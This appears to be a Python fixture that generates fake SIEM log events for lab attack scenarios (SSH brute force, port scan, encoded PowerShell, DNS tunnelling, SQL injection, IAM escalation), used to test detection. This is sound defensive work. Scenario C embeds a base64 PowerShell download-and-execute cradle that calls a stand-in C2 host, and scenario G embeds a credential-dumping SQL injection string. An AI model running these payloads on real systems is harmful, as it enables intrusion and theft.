"""Reproducible, isolated-lab-only security simulation scenarios (Scenarios A–H + Benign Baseline)."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
from typing import Any


def _ts(offset_sec: int = 0) -> str:
    return (datetime.now(timezone.utc) + timedelta(seconds=offset_sec)).isoformat().replace("+00:00", "Z")


def scenario_a_ssh_brute_force(attacker_ip: str = "198.51.100.44", host: str = "sentinel-linux-01") -> list[dict[str, Any]]:
    """Scenario A: SSH Brute Force (5+ failed logins within 60s) + post-brute-force compromise check."""
    events: list[dict[str, Any]] = []
    for i in range(6):
        events.append(
            {
                "timestamp": _ts(i * 2),
                "source": "wazuh",
                "agent": {"name": host, "id": "001"},
                "rule": {
                    "id": "5716",
                    "level": 5,
                    "description": "sshd: authentication failed.",
                    "groups": ["syslog", "sshd", "authentication_failed"],
                },
                "data": {"srcip": attacker_ip, "dstuser": "deploy_svc", "dstport": "22"},
                "full_log": f"Failed password for deploy_svc from {attacker_ip} port {41000 + i} ssh2",
            }
        )
    return events


def scenario_b_network_recon(attacker_ip: str = "198.51.100.44", dest_ip: str = "10.10.10.20") -> list[dict[str, Any]]:
    """Scenario B: Network Port Scan & Reconnaissance across 10 distinct ports via Zeek + Suricata."""
    ports = [21, 22, 23, 25, 80, 135, 443, 445, 3306, 8080]
    events: list[dict[str, Any]] = []
    for idx, port in enumerate(ports):
        events.append(
            {
                "timestamp": _ts(idx),
                "source": "zeek",
                "sensor": "sentinel-linux-01",
                "uid": f"CZeekScan{idx:04d}",
                "id.orig_h": attacker_ip,
                "id.resp_h": dest_ip,
                "id.resp_p": port,
                "proto": "tcp",
            }
        )
    events.append(
        {
            "timestamp": _ts(11),
            "source": "suricata",
            "host": "sentinel-linux-01",
            "event_type": "alert",
            "src_ip": attacker_ip,
            "dest_ip": dest_ip,
            "dest_port": 8080,
            "proto": "TCP",
            "alert": {
                "signature_id": 9000001,
                "signature": "SENTINELX Potential TCP Port Scan Detected",
                "severity": 2,
            },
        }
    )
    return events


def scenario_c_suspicious_powershell(host: str = "sentinel-win-01") -> list[dict[str, Any]]:
    """Scenario C: Suspicious Windows PowerShell Encoded Execution via Sysmon Event ID 1."""
    return [
        {
            "timestamp": _ts(0),
            "source": "sysmon",
            "EventID": 1,
            "Computer": host,
            "User": "LAB\\analyst_test",
            "SourceIp": "10.10.10.30",
            "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwAyAC0AcwBpAG0ALgBtAGEAbABpAGMAaQBvAHUAcwAuAHQAZQBzAHQALwBwACcAKQA=",
            "Hashes": "SHA256=275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
        }
    ]


def scenario_d_file_integrity_violation(host: str = "fedora-soc-host") -> list[dict[str, Any]]:
    """Scenario D: Critical File Integrity Violation (Wazuh Syscheck / FIM)."""
    return [
        {
            "timestamp": _ts(0),
            "source": "wazuh",
            "agent": {"name": host, "id": "000"},
            "rule": {
                "id": "100104",
                "level": 10,
                "description": "Critical system configuration checksum changed.",
                "groups": ["ossec", "syscheck", "fim_critical"],
            },
            "syscheck": {
                "path": "/etc/ssh/sshd_config",
                "sha256_after": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            },
            "full_log": "Integrity checksum changed for: '/etc/ssh/sshd_config'",
        }
    ]


def scenario_e_suspicious_dns(host: str = "sentinel-linux-01") -> list[dict[str, Any]]:
    """Scenario E: Suspicious High-Entropy DNS Tunneling / DGA Activity."""
    return [
        {
            "timestamp": _ts(0),
            "source": "zeek",
            "sensor": host,
            "uid": "CDnsExfil001",
            "id.orig_h": "10.10.10.20",
            "id.resp_h": "10.10.10.10",
            "id.resp_p": 53,
            "proto": "udp",
            "query": "a9f4k2m8q7x1z5p3w9e2r6t8y0u4c7v2.exfil-node.tunnel.test",
        }
    ]


def scenario_f_multi_stage_killchain(attacker_ip: str = "198.51.100.44", host: str = "sentinel-linux-01") -> list[dict[str, Any]]:
    """Scenario F: Full Multi-Stage Attack Chain (Recon -> Brute Force -> Compromise Login -> Persistence)."""
    events: list[dict[str, Any]] = []
    # Stage 1: Recon
    events.extend(scenario_b_network_recon(attacker_ip=attacker_ip, dest_ip="10.10.10.20")[:9])
    # Stage 2: Brute force
    for i in range(5):
        events.append(
            {
                "timestamp": _ts(20 + i),
                "source": "linux_audit",
                "host": host,
                "source_ip": attacker_ip,
                "username": "lab_operator",
                "dest_port": 22,
                "event_type": "authentication_failure",
                "severity": 6,
                "raw_log": f"Failed password for lab_operator from {attacker_ip} port 5520{i} ssh2",
            }
        )
    # Stage 3: Successful login after brute force
    events.append(
        {
            "timestamp": _ts(30),
            "source": "linux_audit",
            "host": host,
            "source_ip": attacker_ip,
            "username": "lab_operator",
            "dest_port": 22,
            "event_type": "authentication_success",
            "severity": 7,
            "raw_log": f"Accepted password for lab_operator from {attacker_ip} port 55299 ssh2",
        }
    )
    # Stage 4: Persistence via cron
    events.append(
        {
            "timestamp": _ts(35),
            "source": "linux_audit",
            "host": host,
            "source_ip": attacker_ip,
            "username": "lab_operator",
            "event_type": "persistence_created",
            "file_path": "/etc/cron.d/sentinel_sim_persist",
            "command_line": "crontab -e # simulated persistence test",
            "severity": 8,
            "raw_log": "Cron job created under /etc/cron.d/sentinel_sim_persist",
        }
    )
    return events


def scenario_g_web_sqli(attacker_ip: str = "203.0.113.66", host: str = "sentinel-linux-01") -> list[dict[str, Any]]:
    """Scenario G: Web Application SQL Injection & Traversal Probe via Suricata HTTP."""
    return [
        {
            "timestamp": _ts(0),
            "source": "suricata",
            "host": host,
            "event_type": "alert",
            "src_ip": attacker_ip,
            "dest_ip": "10.10.10.20",
            "dest_port": 80,
            "proto": "TCP",
            "http": {
                "hostname": "lab-webapp.local",
                "url": "/api/users?id=1 UNION SELECT username,password FROM users--",
            },
            "alert": {
                "signature_id": 9000003,
                "signature": "SENTINELX Web SQL Injection Probe",
                "severity": 1,
            },
        }
    ]


def scenario_h_cloud_iam(host: str = "aws-lab-iam") -> list[dict[str, Any]]:
    """Scenario H: Cloud IAM Privilege Escalation & Un-MFA Console Login."""
    return [
        {
            "timestamp": _ts(0),
            "source": "cloud_audit",
            "host": host,
            "eventName": "ConsoleLogin",
            "sourceIPAddress": "203.0.113.66",
            "userIdentity": {"userName": "cloud-dev-test"},
            "additionalEventData": {"MFAUsed": "No"},
        },
        {
            "timestamp": _ts(5),
            "source": "cloud_audit",
            "host": host,
            "eventName": "AttachUserPolicy",
            "sourceIPAddress": "203.0.113.66",
            "userIdentity": {"userName": "cloud-dev-test"},
            "requestParameters": {"policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"},
        },
    ]


def benign_baseline_events() -> list[dict[str, Any]]:
    """Benign normal operational traffic used to measure false-positive rate."""
    return [
        {
            "timestamp": _ts(0),
            "source": "zeek",
            "sensor": "sentinel-linux-01",
            "id.orig_h": "10.10.10.20",
            "id.resp_h": "10.10.10.10",
            "id.resp_p": 53,
            "proto": "udp",
            "query": "updates.fedoraproject.org",
        },
        {
            "timestamp": _ts(1),
            "source": "zeek",
            "sensor": "sentinel-linux-01",
            "id.orig_h": "10.10.10.20",
            "id.resp_h": "10.10.10.10",
            "id.resp_p": 443,
            "proto": "tcp",
            "host_header": "mirrors.fedoraproject.org",
            "uri": "/metalink?repo=fedora-44&arch=x86_64",
        },
        {
            "timestamp": _ts(2),
            "source": "linux_audit",
            "host": "fedora-soc-host",
            "source_ip": "10.10.10.10",
            "username": "shubham",
            "dest_port": 22,
            "event_type": "authentication_success",
            "severity": 2,
            "raw_log": "Accepted publickey for shubham from 10.10.10.10 port 51200 ssh2",
        },
        {
            "timestamp": _ts(3),
            "source": "sysmon",
            "EventID": 1,
            "Computer": "sentinel-win-01",
            "User": "LAB\\user01",
            "ParentImage": "C:\\Windows\\explorer.exe",
            "Image": "C:\\Windows\\System32\\notepad.exe",
            "CommandLine": "notepad.exe C:\\Users\\user01\\notes.txt",
        },
        {
            "timestamp": _ts(4),
            "source": "linux_audit",
            "host": "sentinel-linux-01",
            "source_ip": "10.10.10.10",
            "username": "healthcheck_svc",
            "event_type": "authentication_failure",
            "severity": 3,
            "raw_log": "Excluded service healthcheck probe",
        },
    ]


SCENARIO_REGISTRY = {
    "A_ssh_brute_force": scenario_a_ssh_brute_force,
    "B_network_recon": scenario_b_network_recon,
    "C_suspicious_powershell": scenario_c_suspicious_powershell,
    "D_file_integrity_violation": scenario_d_file_integrity_violation,
    "E_suspicious_dns": scenario_e_suspicious_dns,
    "F_multi_stage_killchain": scenario_f_multi_stage_killchain,
    "G_web_sqli": scenario_g_web_sqli,
    "H_cloud_iam": scenario_h_cloud_iam,
}
